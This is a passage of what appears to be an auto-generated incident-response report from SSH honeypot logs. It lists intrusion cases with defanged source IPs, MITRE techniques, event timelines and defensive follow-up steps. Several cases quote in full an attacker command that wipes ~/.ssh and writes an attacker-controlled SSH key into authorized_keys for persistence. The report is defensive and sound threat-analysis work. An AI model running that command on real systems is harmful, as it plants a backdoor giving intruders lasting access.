| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `ps aux | head -10` |
| **TTPs (MITRE)** | T1057 · T1078 · T1083 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 07:15:24` | `cowrie.session.connect` |
| `2026-12-16 07:15:24` | `cowrie.client.version` |
| `2026-12-16 07:15:24` | `cowrie.client.kex` |
| `2026-12-16 07:15:25` | `cowrie.login.success` |
| `2026-12-16 07:15:25` | `cowrie.session.params` |
| `2026-12-16 07:15:25` | `cowrie.command.input` |
| `2026-12-16 07:15:25` | `cowrie.log.closed` |
| `2026-12-16 07:15:25` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `5.255.99[.]194` to AbuseIPDB if not already reported
- [ ] Block `5.255.99[.]194` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-2ad871676366

| Field | Detail |
|---|---|
| **Source IP** | `59.179.31[.]238` |
| **First Seen** | 2026-12-16 07:17 |
| **Last Seen** | 2026-12-16 07:18 |
| **Session Duration** | 25s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `cd ~; chattr -ia .ssh; lockr -ia .ssh, cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~, cat /proc/loadavg, uptime, cat /proc/uptime` |
| **Download Attempts** | a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2 |
| **TTPs (MITRE)** | T1021.004 · T1078 · T1083 · T1105 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 07:17:35` | `cowrie.session.connect` |
| `2026-12-16 07:17:35` | `cowrie.client.version` |
| `2026-12-16 07:17:36` | `cowrie.client.kex` |
| `2026-12-16 07:17:37` | `cowrie.login.success` |
| `2026-12-16 07:17:38` | `cowrie.session.params` |
| `2026-12-16 07:17:38` | `cowrie.command.input` |
| `2026-12-16 07:17:38` | `cowrie.command.failed` |
| `2026-12-16 07:17:39` | `cowrie.log.closed` |
| `2026-12-16 07:17:40` | `cowrie.session.params` |
| `2026-12-16 07:17:40` | `cowrie.command.input` |
| `2026-12-16 07:17:40` | `cowrie.session.file_download` |
| `2026-12-16 07:17:40` | `cowrie.log.closed` |
| `2026-12-16 07:17:41` | `cowrie.session.params` |
| `2026-12-16 07:17:41` | `cowrie.command.input` |
| `2026-12-16 07:17:42` | `cowrie.log.closed` |
| … | _40 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `59.179.31[.]238` to AbuseIPDB if not already reported
- [ ] Block `59.179.31[.]238` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Submit download hash(es) to VirusTotal
- [ ] Run Tool 31 malware analyzer on captured payload(s)
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-8625c1cf8df4

| Field | Detail |
|---|---|
| **Source IP** | `65.49.1[.]132` |
| **First Seen** | 2026-12-16 07:23 |
| **Last Seen** | 2026-12-16 07:23 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0[.]0 Safari/537.36 OPR/108.0.0[.]0, Accept: */*, Accept-Encoding: gzip` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 07:23:53` | `cowrie.session.connect` |
| `2026-12-16 07:23:53` | `cowrie.login.success` |
| `2026-12-16 07:23:53` | `cowrie.session.params` |
| `2026-12-16 07:23:53` | `cowrie.command.input` |
| `2026-12-16 07:23:53` | `cowrie.command.input` |
| `2026-12-16 07:23:53` | `cowrie.command.failed` |
| `2026-12-16 07:23:53` | `cowrie.command.input` |
| `2026-12-16 07:23:53` | `cowrie.command.failed` |
| `2026-12-16 07:23:53` | `cowrie.command.input` |
| `2026-12-16 07:23:53` | `cowrie.log.closed` |
| `2026-12-16 07:23:53` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `65.49.1[.]132` to AbuseIPDB if not already reported
- [ ] Block `65.49.1[.]132` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-ae7eb181b93b

| Field | Detail |
|---|---|
| **Source IP** | `212.154.234[.]9` |
| **First Seen** | 2026-12-16 07:24 |
| **Last Seen** | 2026-12-16 07:24 |
| **Session Duration** | 18s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `cd ~; chattr -ia .ssh; lockr -ia .ssh, cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~, cat /proc/loadavg, uptime, cat /proc/uptime` |
| **Download Attempts** | a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2 |
| **TTPs (MITRE)** | T1021.004 · T1078 · T1083 · T1105 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 07:24:30` | `cowrie.session.connect` |
| `2026-12-16 07:24:30` | `cowrie.client.version` |
| `2026-12-16 07:24:30` | `cowrie.client.kex` |
| `2026-12-16 07:24:31` | `cowrie.login.success` |
| `2026-12-16 07:24:32` | `cowrie.session.params` |
| `2026-12-16 07:24:32` | `cowrie.command.input` |
| `2026-12-16 07:24:32` | `cowrie.command.failed` |
| `2026-12-16 07:24:32` | `cowrie.log.closed` |
| `2026-12-16 07:24:33` | `cowrie.session.params` |
| `2026-12-16 07:24:33` | `cowrie.command.input` |
| `2026-12-16 07:24:33` | `cowrie.session.file_download` |
| `2026-12-16 07:24:33` | `cowrie.log.closed` |
| `2026-12-16 07:24:34` | `cowrie.session.params` |
| `2026-12-16 07:24:34` | `cowrie.command.input` |
| `2026-12-16 07:24:34` | `cowrie.log.closed` |
| … | _40 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `212.154.234[.]9` to AbuseIPDB if not already reported
- [ ] Block `212.154.234[.]9` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Submit download hash(es) to VirusTotal
- [ ] Run Tool 31 malware analyzer on captured payload(s)
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-326674938874

| Field | Detail |
|---|---|
| **Source IP** | `45.198.224[.]192` |
| **First Seen** | 2026-12-16 07:32 |
| **Last Seen** | 2026-12-16 07:32 |
| **Session Duration** | 5s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `echo QZ9$((3+4)), (3+4` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 07:32:53` | `cowrie.session.connect` |
| `2026-12-16 07:32:53` | `cowrie.login.success` |
| `2026-12-16 07:32:54` | `cowrie.session.params` |
| `2026-12-16 07:32:54` | `cowrie.command.input` |
| `2026-12-16 07:32:54` | `cowrie.command.input` |
| `2026-12-16 07:32:58` | `cowrie.log.closed` |
| `2026-12-16 07:32:58` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `45.198.224[.]192` to AbuseIPDB if not already reported
- [ ] Block `45.198.224[.]192` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-3c56168e690b

| Field | Detail |
|---|---|
| **Source IP** | `118.145.182[.]105` |
| **First Seen** | 2026-12-16 07:56 |
| **Last Seen** | 2026-12-16 07:56 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `uname -s -m` |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 07:56:35` | `cowrie.session.connect` |
| `2026-12-16 07:56:36` | `cowrie.client.version` |
| `2026-12-16 07:56:36` | `cowrie.client.kex` |
| `2026-12-16 07:56:37` | `cowrie.login.success` |
| `2026-12-16 07:56:38` | `cowrie.session.params` |
| `2026-12-16 07:56:38` | `cowrie.command.input` |
| `2026-12-16 07:56:39` | `cowrie.log.closed` |
| `2026-12-16 07:56:39` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `118.145.182[.]105` to AbuseIPDB if not already reported
- [ ] Block `118.145.182[.]105` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-f223c3557f74

| Field | Detail |
|---|---|
| **Source IP** | `42.51.33[.]22` |
| **First Seen** | 2026-12-16 07:56 |
| **Last Seen** | 2026-12-16 08:02 |
| **Session Duration** | 320s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 07:56:39` | `cowrie.session.connect` |
| `2026-12-16 07:56:43` | `cowrie.client.version` |
| `2026-12-16 07:56:43` | `cowrie.client.kex` |
| `2026-12-16 07:57:00` | `cowrie.login.success` |
| `2026-12-16 08:02:00` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `42.51.33[.]22` to AbuseIPDB if not already reported
- [ ] Block `42.51.33[.]22` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-674a034ca6c4

| Field | Detail |
|---|---|
| **Source IP** | `180.151.90[.]46` |
| **First Seen** | 2026-12-16 07:56 |
| **Last Seen** | 2026-12-16 07:57 |
| **Session Duration** | 48s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `uname -s -m` |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 07:56:49` | `cowrie.session.connect` |
| `2026-12-16 07:56:54` | `cowrie.client.version` |
| `2026-12-16 07:56:54` | `cowrie.client.kex` |
| `2026-12-16 07:57:22` | `cowrie.login.success` |
| `2026-12-16 07:57:32` | `cowrie.session.params` |
| `2026-12-16 07:57:32` | `cowrie.command.input` |
| `2026-12-16 07:57:38` | `cowrie.log.closed` |
| `2026-12-16 07:57:38` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `180.151.90[.]46` to AbuseIPDB if not already reported
- [ ] Block `180.151.90[.]46` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-8d54ba1bc59b

| Field | Detail |
|---|---|
| **Source IP** | `182.77.72[.]198` |
| **First Seen** | 2026-12-16 07:57 |
| **Last Seen** | 2026-12-16 07:57 |
| **Session Duration** | 53s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `uname -s -m` |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 07:57:01` | `cowrie.session.connect` |
| `2026-12-16 07:57:04` | `cowrie.client.version` |
| `2026-12-16 07:57:04` | `cowrie.client.kex` |
| `2026-12-16 07:57:37` | `cowrie.login.success` |
| `2026-12-16 07:57:49` | `cowrie.session.params` |
| `2026-12-16 07:57:49` | `cowrie.command.input` |
| `2026-12-16 07:57:55` | `cowrie.log.closed` |
| `2026-12-16 07:57:55` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `182.77.72[.]198` to AbuseIPDB if not already reported
- [ ] Block `182.77.72[.]198` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-9be1b8040f62

| Field | Detail |
|---|---|
| **Source IP** | `216.147.123[.]116` |
| **First Seen** | 2026-12-16 07:58 |
| **Last Seen** | 2026-12-16 08:03 |
| **Session Duration** | 300s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `cd ~; chattr -ia .ssh; lockr -ia .ssh, cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~` |
| **Download Attempts** | a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2 |
| **TTPs (MITRE)** | T1021.004 · T1078 · T1105 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 07:58:05` | `cowrie.session.connect` |
| `2026-12-16 07:58:05` | `cowrie.client.version` |
| `2026-12-16 07:58:06` | `cowrie.client.kex` |
| `2026-12-16 07:58:06` | `cowrie.login.success` |
| `2026-12-16 07:58:07` | `cowrie.session.params` |
| `2026-12-16 07:58:07` | `cowrie.command.input` |
| `2026-12-16 07:58:07` | `cowrie.command.failed` |
| `2026-12-16 07:58:07` | `cowrie.log.closed` |
| `2026-12-16 07:58:08` | `cowrie.session.params` |
| `2026-12-16 07:58:08` | `cowrie.command.input` |
| `2026-12-16 07:58:08` | `cowrie.session.file_download` |
| `2026-12-16 07:58:08` | `cowrie.log.closed` |
| `2026-12-16 08:03:06` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `216.147.123[.]116` to AbuseIPDB if not already reported
- [ ] Block `216.147.123[.]116` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Submit download hash(es) to VirusTotal
- [ ] Run Tool 31 malware analyzer on captured payload(s)
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-dbf182504cac

| Field | Detail |
|---|---|
| **Source IP** | `216.147.123[.]116` |
| **First Seen** | 2026-12-16 07:58 |
| **Last Seen** | 2026-12-16 07:58 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 07:58:09` | `cowrie.session.connect` |
| `2026-12-16 07:58:09` | `cowrie.client.version` |
| `2026-12-16 07:58:09` | `cowrie.client.kex` |
| `2026-12-16 07:58:10` | `cowrie.login.success` |
| `2026-12-16 07:58:10` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `216.147.123[.]116` to AbuseIPDB if not already reported
- [ ] Block `216.147.123[.]116` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-9a8553cb5f71

| Field | Detail |
|---|---|
| **Source IP** | `51.75.27[.]218` |
| **First Seen** | 2026-12-16 08:14 |
| **Last Seen** | 2026-12-16 08:15 |
| **Session Duration** | 13s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `cd ~; chattr -ia .ssh; lockr -ia .ssh, cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~, cat /proc/loadavg, uptime, cat /proc/uptime` |
| **Download Attempts** | a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2 |
| **TTPs (MITRE)** | T1021.004 · T1078 · T1083 · T1105 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 08:14:54` | `cowrie.session.connect` |
| `2026-12-16 08:14:54` | `cowrie.client.version` |
| `2026-12-16 08:14:54` | `cowrie.client.kex` |
| `2026-12-16 08:14:55` | `cowrie.login.success` |
| `2026-12-16 08:14:55` | `cowrie.session.params` |
| `2026-12-16 08:14:55` | `cowrie.command.input` |
| `2026-12-16 08:14:55` | `cowrie.command.failed` |
| `2026-12-16 08:14:56` | `cowrie.log.closed` |
| `2026-12-16 08:14:56` | `cowrie.session.params` |
| `2026-12-16 08:14:56` | `cowrie.command.input` |
| `2026-12-16 08:14:56` | `cowrie.session.file_download` |
| `2026-12-16 08:14:56` | `cowrie.log.closed` |
| `2026-12-16 08:14:57` | `cowrie.session.params` |
| `2026-12-16 08:14:57` | `cowrie.command.input` |
| `2026-12-16 08:14:57` | `cowrie.log.closed` |
| … | _40 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `51.75.27[.]218` to AbuseIPDB if not already reported
- [ ] Block `51.75.27[.]218` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Submit download hash(es) to VirusTotal
- [ ] Run Tool 31 malware analyzer on captured payload(s)
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-63659b981757

| Field | Detail |
|---|---|
| **Source IP** | `103.63.108[.]25` |
| **First Seen** | 2026-12-16 08:16 |
| **Last Seen** | 2026-12-16 08:16 |
| **Session Duration** | 9s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `cd ~; chattr -ia .ssh; lockr -ia .ssh, cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~` |
| **Download Attempts** | a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2 |
| **TTPs (MITRE)** | T1021.004 · T1078 · T1105 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 08:16:24` | `cowrie.session.connect` |
| `2026-12-16 08:16:24` | `cowrie.client.version` |
| `2026-12-16 08:16:24` | `cowrie.client.kex` |
| `2026-12-16 08:16:25` | `cowrie.login.success` |
| `2026-12-16 08:16:26` | `cowrie.session.params` |
| `2026-12-16 08:16:26` | `cowrie.command.input` |
| `2026-12-16 08:16:26` | `cowrie.command.failed` |
| `2026-12-16 08:16:27` | `cowrie.log.closed` |
| `2026-12-16 08:16:28` | `cowrie.session.params` |
| `2026-12-16 08:16:28` | `cowrie.command.input` |
| `2026-12-16 08:16:28` | `cowrie.session.file_download` |
| `2026-12-16 08:16:28` | `cowrie.log.closed` |
| `2026-12-16 08:16:34` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `103.63.108[.]25` to AbuseIPDB if not already reported
- [ ] Block `103.63.108[.]25` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Submit download hash(es) to VirusTotal
- [ ] Run Tool 31 malware analyzer on captured payload(s)
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-893740808804

| Field | Detail |
|---|---|
| **Source IP** | `103.63.108[.]25` |
| **First Seen** | 2026-12-16 08:16 |
| **Last Seen** | 2026-12-16 08:16 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 08:16:28` | `cowrie.session.connect` |
| `2026-12-16 08:16:28` | `cowrie.client.version` |
| `2026-12-16 08:16:29` | `cowrie.client.kex` |
| `2026-12-16 08:16:30` | `cowrie.login.success` |
| `2026-12-16 08:16:30` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `103.63.108[.]25` to AbuseIPDB if not already reported
- [ ] Block `103.63.108[.]25` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### Additional priority cases (287) — compact view

| Case | Severity | Source IP | First Seen | Auth | Cmds | DL | TTPs |
|---|---|---|---|---|---|---|---|
| IR-856ad26c3710 | HIGH | `181.62.56[.]93` | 2026-12-16 08:20 | Y | 16 | 1 | `T1021.004 · T1078 · T1083` |
| IR-ee55e80f2252 | HIGH | `92.118.39[.]63` | 2026-12-16 08:32 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-c8ba39caecd0 | HIGH | `92.118.39[.]63` | 2026-12-16 08:42 | Y | 0 | 0 | `T1078 · T1592` |
| IR-df36bcabef01 | HIGH | `92.118.39[.]63` | 2026-12-16 08:58 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-967470d8835b | HIGH | `92.118.39[.]63` | 2026-12-16 09:00 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-c81dab5ace33 | HIGH | `92.118.39[.]63` | 2026-12-16 09:01 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-c66d9e7e049b | HIGH | `92.118.39[.]63` | 2026-12-16 09:03 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-11cf5fd50873 | HIGH | `92.118.39[.]63` | 2026-12-16 09:04 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-c48cd0fe9fb4 | HIGH | `92.118.39[.]63` | 2026-12-16 09:06 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-0658467d0249 | HIGH | `92.118.39[.]63` | 2026-12-16 09:09 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-97c1472d1f91 | HIGH | `92.118.39[.]63` | 2026-12-16 09:10 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-8f0a12f7e129 | HIGH | `156.232.10[.]218` | 2026-12-16 09:10 | Y | 16 | 1 | `T1021.004 · T1078 · T1083` |
| IR-e228cb94dd0b | HIGH | `92.118.39[.]63` | 2026-12-16 09:12 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-672e2292eaca | HIGH | `92.118.39[.]63` | 2026-12-16 09:13 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-36fe8fba5440 | HIGH | `92.118.39[.]63` | 2026-12-16 09:15 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-5eb8e6e681f0 | HIGH | `92.118.39[.]63` | 2026-12-16 09:16 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-a983bad68aa8 | HIGH | `92.118.39[.]63` | 2026-12-16 09:18 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-7ddd6e988a40 | HIGH | `92.118.39[.]63` | 2026-12-16 09:19 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-2a1f16dde990 | HIGH | `92.118.39[.]63` | 2026-12-16 09:21 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-358db7835b5e | HIGH | `92.118.39[.]63` | 2026-12-16 09:22 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-42e99a1999bf | HIGH | `92.118.39[.]63` | 2026-12-16 09:24 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-6473e7bb5c30 | HIGH | `92.118.39[.]63` | 2026-12-16 09:25 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-0ce540748e5c | HIGH | `92.118.39[.]63` | 2026-12-16 09:26 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-4d8b1c99f321 | HIGH | `92.118.39[.]63` | 2026-12-16 09:28 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-80d0e24ccc51 | HIGH | `92.118.39[.]63` | 2026-12-16 09:29 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-63379b42c1c4 | HIGH | `92.118.39[.]63` | 2026-12-16 09:31 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-eb205bcf829d | HIGH | `92.118.39[.]63` | 2026-12-16 09:33 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-c8782808885e | HIGH | `92.118.39[.]63` | 2026-12-16 09:35 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-1e11d960ef2c | HIGH | `92.118.39[.]63` | 2026-12-16 09:37 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-f7acd154d8b1 | HIGH | `45.198.224[.]192` | 2026-12-16 09:52 | Y | 2 | 0 | `T1078` |
| IR-739c8b4c7782 | HIGH | `92.118.39[.]71` | 2026-12-16 10:07 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-73b971182394 | HIGH | `92.118.39[.]71` | 2026-12-16 10:09 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-d70334cfda71 | HIGH | `92.118.39[.]71` | 2026-12-16 10:11 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-416c8351ed2e | HIGH | `92.118.39[.]71` | 2026-12-16 10:13 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-45372c7b7d3a | HIGH | `92.118.39[.]71` | 2026-12-16 10:15 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-e3d172495814 | HIGH | `92.118.39[.]71` | 2026-12-16 10:19 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-2d8cf4613fbc | HIGH | `129.121.144[.]245` | 2026-12-16 10:20 | Y | 16 | 1 | `T1021.004 · T1078 · T1083` |
| IR-933f426f14d7 | HIGH | `132.226.92[.]209` | 2026-12-16 10:20 | Y | 16 | 1 | `T1021.004 · T1078 · T1083` |
| IR-25312096dca6 | HIGH | `92.118.39[.]71` | 2026-12-16 10:21 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-b645ad99c383 | HIGH | `92.118.39[.]71` | 2026-12-16 10:23 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-62aef60baea7 | HIGH | `92.118.39[.]71` | 2026-12-16 10:24 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-b3ec9c269b9a | HIGH | `66.228.53[.]46` | 2026-12-16 10:25 | Y | 3 | 0 | `T1078` |
| IR-7cff5ecba9b6 | HIGH | `92.118.39[.]71` | 2026-12-16 10:26 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-c956865d9731 | HIGH | `159.65.135[.]131` | 2026-12-16 10:28 | Y | 1 | 0 | `T1078 · T1592` |
| IR-b2df8638c0fb | HIGH | `92.118.39[.]71` | 2026-12-16 10:28 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
